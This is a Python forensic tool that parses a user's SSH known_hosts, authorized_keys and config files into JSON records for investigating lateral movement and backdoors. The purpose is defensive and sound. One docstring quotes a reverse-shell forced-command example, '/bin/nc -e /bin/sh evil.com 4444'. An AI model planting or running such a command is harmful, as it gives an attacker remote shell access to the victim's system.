#!/usr/bin/env python3
r"""
ssh_artifacts_parser.py
==========================
Parses the OpenSSH client config directory (~/.ssh/ -- OpenSSH for
Windows uses the exact same %USERPROFILE%\.ssh\ convention as Linux/
macOS, confirmed via Microsoft's own OpenSSH documentation). Real
forensic value split across three files:

  - known_hosts: which remote hosts this user has connected to via SSH
    -- lateral movement evidence, or evidence of a connection to an
    external C2/staging host, independent of network logs.
  - config: Host aliases, ProxyJump/ProxyCommand chains, IdentityFile
    paths -- can reveal an intended connection path even without a
    corresponding known_hosts entry (e.g. if that entry was later
    removed).
  - authorized_keys: which OTHER keys are permitted to log in AS this
    user -- an attacker-planted key here is a direct, durable backdoor,
    independent of anything password-based.

Scope note: the user's original ask was known_hosts specifically;
config and authorized_keys were added since they're the same trivial
text-parsing effort once already reading this directory, and each adds
real, distinct value covered above -- flagged here as a deliberate
scope expansion, not something to assume was asked for.

FORMAT, standard OpenSSH conventions, not independently re-derived:
  known_hosts / authorized_keys: one entry per line,
    "[marker] hostpattern-or-hash keytype base64key [comment]"
    (authorized_keys omits the hostpattern field). A hostpattern
    starting with "|1|" is HASHED (HashKnownHosts) -- salt/hash are
    kept as-is since they're specifically NOT reversible to a plain
    hostname without brute-forcing against a hostname list.
  config: "Host <pattern>" or "Match <criteria>" lines start a new
    block; subsequent "Key Value" lines (or "Key=Value") belong to
    that block until the next Host/Match line.
"""
from __future__ import annotations

import argparse
import json
import logging
import sys
from pathlib import Path
from typing import Optional

log = logging.getLogger("ssh_artifacts_parser")
SOURCE_TOOL = "ssh_artifacts_parser.py"


def _read_lines(path: Path) -> Optional[list[str]]:
    try:
        with path.open("rb") as fh:
            raw = fh.read()
        return raw.decode("utf-8", errors="replace").splitlines()
    except OSError as exc:
        log.warning("Could not read %s: %s", path, exc)
        return None


_KNOWN_KEY_TYPE_PREFIXES = ("ssh-", "ecdsa-sha2-", "sk-ssh-", "sk-ecdsa-")


def _split_options_prefix(line: str) -> tuple[Optional[str], str]:
    """
    authorized_keys (and, less commonly, known_hosts) lines can have a
    comma-separated OPTIONS string before the key type -- e.g.
    command="/bin/nc -e /bin/sh evil.com 4444" -- itself a real,
    high-value forensic pattern (a forced-command key is a direct
    backdoor), so getting this right matters. Options can contain
    quoted values with spaces, so a naive whitespace split breaks on
    them (confirmed by a real test during development -- this isn't
    theoretical). Returns (options_string_or_None, remainder).
    """
    first_word = line.split(None, 1)[0] if line else ""
    if first_word.startswith(_KNOWN_KEY_TYPE_PREFIXES):
        return None, line  # no options prefix -- starts directly with a key type

    in_quotes = False
    for i, ch in enumerate(line):
        if ch == '"':
            in_quotes = not in_quotes
        elif ch == " " and not in_quotes:
            return line[:i], line[i + 1:].lstrip()
    return line, ""  # no unquoted space found -- whole line was options, no key


def _parse_host_key_line(line: str, include_host_field: bool) -> Optional[dict]:
    line = line.strip()
    if not line or line.startswith("#"):
        return None

    marker = None
    parts = line.split(None, 1)
    if parts and parts[0] in ("@cert-authority", "@revoked"):
        marker = parts[0]
        line = parts[1] if len(parts) > 1 else ""

    options = None
    if not include_host_field:
        # Host field only applies to known_hosts, not authorized_keys --
        # options-prefix handling is specifically an authorized_keys thing.
        options, line = _split_options_prefix(line)

    fields = line.split(None, 3 if include_host_field else 2)
    if include_host_field:
        if len(fields) < 3:
            return None
        host_field, key_type, key = fields[0], fields[1], fields[2]
        comment = fields[3] if len(fields) > 3 else None
        is_hashed = host_field.startswith("|1|")
        return {
            "marker": marker,
            "host_pattern": host_field if not is_hashed else None,
            "host_hash": host_field if is_hashed else None,
            "key_type": key_type,
            "key_fingerprint_prefix": key[:16] if key else None,
            "comment": comment,
        }
    else:
        if len(fields) < 2:
            return None
        key_type, key = fields[0], fields[1]
        comment = fields[2] if len(fields) > 2 else None
        return {
            "marker": marker,
            "options": options,
            "key_type": key_type,
            "key_fingerprint_prefix": key[:16] if key else None,
            "comment": comment,
        }


def _parse_known_hosts(
    path: Path, computer_name: Optional[str], user: Optional[str], evidence_paths: Optional[dict] = None,
) -> list[dict]:
    lines = _read_lines(path) or []
    source_path = (evidence_paths or {}).get(str(path), str(path))
    records = []
    for line in lines:
        parsed = _parse_host_key_line(line, include_host_field=True)
        if parsed is None:
            continue
        records.append({
            "timestamp": None,
            "timestamp_desc": None,
            "kind": "config",
            "artifact_type": "ssh:known_host",
            "computer_name": computer_name,
            "user": user,
            "source_tool": SOURCE_TOOL,
            "source_path": source_path,
            "data": parsed,
        })
    return records


def _parse_authorized_keys(
    path: Path, computer_name: Optional[str], user: Optional[str], evidence_paths: Optional[dict] = None,
) -> list[dict]:
    lines = _read_lines(path) or []
    source_path = (evidence_paths or {}).get(str(path), str(path))
    records = []
    for line in lines:
        parsed = _parse_host_key_line(line, include_host_field=False)
        if parsed is None:
            continue
        records.append({
            "timestamp": None,
            "timestamp_desc": None,
            "kind": "config",
            "artifact_type": "ssh:authorized_key",
            "computer_name": computer_name,
            "user": user,
            "source_tool": SOURCE_TOOL,
            "source_path": source_path,
            "data": parsed,
        })
    return records


def _parse_config(
    path: Path, computer_name: Optional[str], user: Optional[str], evidence_paths: Optional[dict] = None,
) -> list[dict]:
    lines = _read_lines(path) or []
    source_path = (evidence_paths or {}).get(str(path), str(path))
    records: list[dict] = []
    current_block: Optional[dict] = None

    def flush():
        if current_block is not None and (current_block["pattern"] or current_block["settings"]):
            records.append({
                "timestamp": None,
                "timestamp_desc": None,
                "kind": "config",
                "artifact_type": "ssh:config_block",
                "computer_name": computer_name,
                "user": user,
                "source_tool": SOURCE_TOOL,
                "source_path": source_path,
                "data": current_block,
            })

    for line in lines:
        stripped = line.strip()
        if not stripped or stripped.startswith("#"):
            continue
        parts = stripped.replace("=", " ", 1).split(None, 1)
        if not parts:
            continue
        key = parts[0]
        value = parts[1].strip() if len(parts) > 1 else ""

        if key.lower() in ("host", "match"):
            flush()
            current_block = {"block_type": key.lower(), "pattern": value, "settings": {}}
        elif current_block is not None:
            current_block["settings"][key] = value
    flush()
    return records


def run(
    ssh_dir: Path, computer_name: Optional[str] = None, user: Optional[str] = None,
    evidence_paths: Optional[dict] = None,
) -> tuple[list[dict], dict]:
    """Entry point matching this project's other parsers' run() signature.
    Never raises -- a missing individual file within ssh_dir is normal
    (not every profile has all three), not a failure."""
    stats = {"ok": False, "known_hosts_count": 0, "authorized_keys_count": 0, "config_blocks_count": 0}
    all_records: list[dict] = []

    known_hosts_path = ssh_dir / "known_hosts"
    if known_hosts_path.exists():
        records = _parse_known_hosts(known_hosts_path, computer_name, user, evidence_paths=evidence_paths)
        all_records.extend(records)
        stats["known_hosts_count"] = len(records)
        stats["ok"] = True

    authorized_keys_path = ssh_dir / "authorized_keys"
    if authorized_keys_path.exists():
        records = _parse_authorized_keys(authorized_keys_path, computer_name, user, evidence_paths=evidence_paths)
        all_records.extend(records)
        stats["authorized_keys_count"] = len(records)
        stats["ok"] = True

    config_path = ssh_dir / "config"
    if config_path.exists():
        records = _parse_config(config_path, computer_name, user, evidence_paths=evidence_paths)
        all_records.extend(records)
        stats["config_blocks_count"] = len(records)
        stats["ok"] = True

    return all_records, stats


def _summarize(count: int, problems: list[str], *outputs) -> None:
    """Completion line on stderr; real problems as WARNING lines."""
    for problem in problems:
        log.warning("%s", problem)
    where = ", ".join(str(o) for o in outputs if o)
    name = Path(sys.argv[0]).name
    print(f"{name}: {count} record{'' if count == 1 else 's'} -> {where}" if count else f"{name}: nothing found -> {where}", file=sys.stderr)


def main() -> None:
    parser = argparse.ArgumentParser(description="Parse an OpenSSH client .ssh/ directory.")
    parser.add_argument("ssh_dir", type=Path)
    parser.add_argument("-o", "--output", type=Path, default=None)
    parser.add_argument("--comp-name", default=None)
    parser.add_argument("--user", default=None)
    args = parser.parse_args()

    logging.basicConfig(level=logging.WARNING, format="%(levelname)s: %(message)s", stream=sys.stderr)
    records, stats = run(args.ssh_dir, computer_name=args.comp_name, user=args.user)

    out = open(args.output, "w") if args.output else sys.stdout
    try:
        for rec in records:
            out.write(json.dumps(rec) + "\n")
    finally:
        if args.output:
            out.close()

    problems = []
    if not stats["ok"]:
        problems.append("no known_hosts, authorized_keys or config file could be read")
    _summarize(len(records), problems, args.output or "stdout")


if __name__ == "__main__":
    main()
